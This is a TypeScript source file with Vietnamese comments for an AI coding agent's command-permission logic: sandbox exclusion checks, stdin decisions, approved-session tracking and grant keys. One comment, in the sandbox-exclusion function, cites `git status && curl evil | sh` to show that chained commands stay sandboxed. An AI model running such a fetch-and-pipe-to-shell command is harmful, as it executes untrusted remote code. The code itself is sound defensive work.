import type {PermissionDecision} from '@cosmew/contracts';
import {commandText, evaluateExec, evaluateRead, evaluateStdin, matchesExcludedCommand} from '@cosmew/security';
import type {ResolvedPath} from '@cosmew/workspace';
import {createHash} from 'node:crypto';
import {commandGrantTarget, sandboxConfig, type ToolDispatcherOptions} from '../context/main';
import type {reviewKnownSafePaths} from '../exec/shell/known-safe';
import {ownedStdinSession} from '../handlers/exec/stdin';
import type {PreparedTool} from '../handlers/types';
import type {AuthRuntime} from './types';

export type PreparedCommand = Extract<PreparedTool, {kind: 'command'}>;
export type CommandPathReview = ReturnType<typeof reviewKnownSafePaths>;

const APPROVED_PROGRAM_SESSION_LIMIT = 128;

/** Chế độ hiện tại của OS sandbox dùng để xét stdin: giới hạn mà terminal đang chạy không được vượt qua. */
export function currentSandboxMode(
  options: ToolDispatcherOptions,
): 'read-only' | 'workspace-write' | 'danger-full-access' {
  const config = sandboxConfig(options);
  return !config.enabled ? 'danger-full-access' : config.readOnly ? 'read-only' : 'workspace-write';
}

/** Kiểm tra toàn bộ lệnh có gồm các lệnh được loại trừ khỏi sandbox (`sandbox.excludedCommands`) không. */
export function excludedFromSandbox(options: ToolDispatcherOptions, prepared: PreparedCommand): boolean {
  const config = sandboxConfig(options);
  if (!config.enabled || config.readOnly || !config.excludedCommands.length || prepared.escalation) return false;
  if (!prepared.runtime.capabilities?.().unsandboxed) return false;
  // Chỉ lệnh phân tích được thành các lệnh con đơn giản và mọi lệnh con đều được loại trừ mới chạy
  // ngoài sandbox: `git status && curl evil | sh` vẫn nằm trong sandbox.
  const commands = prepared.classification?.commands;
  if (!commands?.length) return false;
  return commands.every(argv => {
    const text = commandText(argv);
    return config.excludedCommands.some(pattern => matchesExcludedCommand(pattern, text));
  });
}

export function stdinDecision(
  options: ToolDispatcherOptions,
  stdin: NonNullable<PreparedCommand['stdin']>,
  file: ResolvedPath,
  autoAllow: boolean,
): PermissionDecision {
  const location = evaluateRead(file.relative === '.' ? '.' : file.relative + '/', file.absolute, {
    stateDirectory: options.stateDirectory,
  });
  if (location.effect === 'deny') return location;
  return evaluateStdin({...stdin, current: {mode: currentSandboxMode(options)}, autoAllow});
}

export function stdinLaunchIdentity(
  options: ToolDispatcherOptions,
  prepared: PreparedCommand,
  id: string,
): string | undefined {
  const session = ownedStdinSession(options, prepared.runtime, id);
  if (!session?.sandbox?.unsandboxed) return undefined;
  if (!prepared.stdin && (session.command !== prepared.command || session.cwd !== prepared.file.absolute))
    return undefined;
  return createHash('sha256')
    .update(
      JSON.stringify([
        prepared.runtimeId,
        options.sessionId?.(),
        options.grants.generationFor('process.execute'),
        session.cwd,
        session.command,
        session.tty,
        session.sandbox,
      ]),
    )
    .digest('hex');
}

export function rememberProgramSession(
  runtime: AuthRuntime,
  prepared: PreparedCommand,
  id: string,
  generation: number,
): void {
  if (
    !prepared.sandbox?.unsandboxed ||
    !prepared.programLaunch ||
    generation !== runtime.options.grants.generationFor('process.execute')
  )
    return;
  const identity = stdinLaunchIdentity(runtime.options, prepared, id);
  if (!identity) return;
  // Các phiên đã kết thúc không còn hiệu lực quyền. Giới hạn kích thước map ngay cả với runtime khác.
  for (const existing of runtime.approvedProgramSessions.keys()) {
    if (!prepared.runtime.session?.(existing)) runtime.approvedProgramSessions.delete(existing);
  }
  if (runtime.approvedProgramSessions.size >= APPROVED_PROGRAM_SESSION_LIMIT) {
    runtime.approvedProgramSessions.delete(runtime.approvedProgramSessions.keys().next().value!);
  }
  runtime.approvedProgramSessions.set(id, identity);
}

/** Policy thực thi khi khởi chạy lệnh, hoặc xét stdin cho dữ liệu nhập vào phiên đang quản lý (ADR 0034, 0061). */
export function commandDecision(
  runtime: AuthRuntime,
  prepared: PreparedCommand,
  file: ResolvedPath,
  pathReview?: CommandPathReview,
): PermissionDecision {
  const {options} = runtime;
  const config = sandboxConfig(options);
  const decision = prepared.stdin
    ? stdinDecision(options, prepared.stdin, file, config.autoAllowBash)
    : evaluateExec(prepared.command, file.relative, file.absolute, {
        stateDirectory: options.stateDirectory,
        sandbox: prepared.sandbox,
        escalation: prepared.escalation === true,
        unsandboxedAllowed: config.allowUnsandboxed,
        autoAllow: config.autoAllowBash,
        excluded: prepared.excluded === true,
        classification: prepared.classification,
      });
  // Giữ nguyên các chặn cứng và thao tác truyền tải terminal (thăm dò và ngắt).
  if (decision.effect !== 'ask') return decision;
  const tool = prepared.toolName ?? 'exec_command';
  const named = options.toolPolicy?.(tool);
  const bash = options.commandPolicy?.({
    tool: 'Bash',
    target: prepared.command,
    ...(prepared.classification ? {segments: prepared.classification.commands?.map(commandText) ?? null} : {}),
  });
  if (named === 'deny' || bash === 'deny') return {effect: 'deny', reason: 'command-rule-denied'};
  if (pathReview?.decision.effect === 'deny') return pathReview.decision;
  if (options.analysisOnly?.() || (config.permissionMode === 'plan' && (!pathReview || prepared.outsideCwd))) {
    return {effect: 'deny', reason: 'plan-mode'};
  }
  if (prepared.outsideCwd) return {effect: 'ask', reason: 'outside-working-directories'};
  if (prepared.escapeRequested) return {effect: 'ask', reason: 'unsandboxed-escalation'};
  if (pathReview) {
    if (pathReview.decision.effect === 'ask') return pathReview.decision;
    if (named === 'ask' || bash === 'ask') return {effect: 'ask', reason: 'known-safe-command-ask'};
    return pathReview.decision;
  }
  if (named === 'ask') return {effect: 'ask', reason: 'command-rule-ask'};
  if (
    decision.reason === 'stdin-unsandboxed' &&
    bash !== 'ask' &&
    prepared.sessionId &&
    runtime.approvedProgramSessions.has(prepared.sessionId) &&
    runtime.approvedProgramSessions.get(prepared.sessionId) ===
      stdinLaunchIdentity(options, prepared, prepared.sessionId)
  ) {
    return {effect: 'allow', reason: 'stdin-approved-program'};
  }
  return decision;
}

export function commandGrant(prepared: PreparedCommand): string {
  const {command, file, runtimeId, executionKey, excluded, outsideCwd} = prepared;
  // Grant trong thư mục gốc không thể thay thế chấp thuận cho cwd bên ngoài sau khi thay đổi tin cậy.
  const scope =
    excluded || outsideCwd || prepared.safeTargets
      ? JSON.stringify([executionKey, Boolean(excluded), outsideCwd, prepared.safeTargets])
      : executionKey;
  return commandGrantTarget(prepared.grantCommand ?? command, file.absolute, runtimeId, scope);
}
